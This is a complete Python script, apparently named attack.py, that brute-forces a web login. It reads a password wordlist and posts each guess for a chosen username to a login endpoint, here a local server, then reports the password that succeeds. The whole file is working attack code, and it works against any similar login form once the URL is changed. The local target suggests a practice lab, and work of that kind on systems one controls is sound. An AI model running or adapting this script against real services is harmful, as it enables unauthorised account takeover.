import requests
import sys
import time

# ---------------- CONFIG ----------------
url = "http://127.0.0.1:5000/login"

# ---------------- INPUT ----------------
if len(sys.argv) != 2:
    print("Usage: python attack.py <username>")
    sys.exit()

username = sys.argv[1]

# ---------------- LOAD PASSWORD FILE ----------------
try:
    with open("password_list.txt", "r", encoding="utf-8", errors="ignore") as f:
        passwords = f.readlines()
except FileNotFoundError:
    print("password_list.txt not found!")
    sys.exit()

print(f"\nStarting attack on user: {username}\n")

# ---------------- ATTACK LOOP ----------------
for pwd in passwords:
    password = pwd.strip()

    data = {
        "username": username,
        "password": password
    }

    response = requests.post(url, data=data)

    print(f"Trying: {password}")

    # SUCCESS CONDITION
    if "Invalid password" not in response.text and "Account locked" not in response.text:
        print(f"\n[+] SUCCESS! Password found: {password}")
        break

    # LOCK CONDITION
    if "Account locked" in response.text:
        print("\n[!] Account locked. Stopping attack.")
        break

